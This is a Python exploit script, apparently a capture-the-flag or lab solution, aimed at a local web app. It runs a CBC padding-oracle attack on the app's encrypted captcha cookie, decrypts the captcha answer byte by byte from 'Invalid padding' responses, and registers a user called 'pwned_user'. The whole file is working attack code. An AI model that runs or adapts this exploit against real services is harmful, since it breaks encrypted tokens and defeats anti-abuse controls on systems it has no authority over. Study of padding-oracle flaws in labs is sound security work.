#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import base64, re, sys, requests

BASE = "http://127.0.0.1:33006/"
s = requests.Session()
r = s.get(BASE, timeout=10)
csrf = re.search(r'name="csrf_token"[^>]*value="([^"]+)"', r.text).group(1)
cap = s.cookies.get("captcha")
raw = base64.b64decode(cap)
print("[*] captcha cookie = %s (%d bytes)" % (cap, len(raw)))

n = {"c": 0}

def send(ct_b64, username="oracle_probe"):
    s.cookies.set("captcha", ct_b64, domain="127.0.0.1", path="/")
    data = {"csrf_token": csrf, "username": username, "captcha": "zzzz"}
    resp = s.post(BASE, data=data, timeout=10, allow_redirects=False)
    n["c"] += 1
    return resp

def pad_ok(prev, block):
    resp = send(base64.b64encode(prev + block).decode())
    return "Invalid padding" not in resp.text

IV, CT = raw[:16], raw[16:32]
inter = bytearray(16)
for pad in range(1, 17):
    idx = 16 - pad
    cand = None
    for g in range(256):
        prev = bytearray(IV)
        for k in range(1, pad):
            prev[16 - k] = inter[16 - k] ^ pad
        prev[idx] = g
        if not pad_ok(bytes(prev), CT):
            continue
        if pad == 1:
            prev2 = bytearray(prev)
            prev2[14] ^= 0xFF
            if pad_ok(bytes(prev2), CT):
                continue
        cand = g
        break
    if cand is None:
        print("[-] no candidate for pad=%d (calls=%d)" % (pad, n["c"]))
        sys.exit(1)
    inter[idx] = cand ^ pad
    print("[*] pad=%2d byte=0x%02x calls=%d" % (pad, cand, n["c"]))

plain = bytes(a ^ b for a, b in zip(inter, IV))
print("[+] plaintext block = %r" % plain)
padlen = plain[-1]
code = plain[:-padlen] if 0 < padlen <= 16 and plain.endswith(bytes([padlen]) * padlen) else plain
print("[+] captcha answer  = %r" % code)
try:
    print("[+] as text        = %s" % code.decode())
except Exception:
    pass

resp = send(cap, username="pwned_user")
print("[*] register status=%s body=%r" % (resp.status_code, resp.text[:300]))
print("[*] total requests = %d" % n["c"])
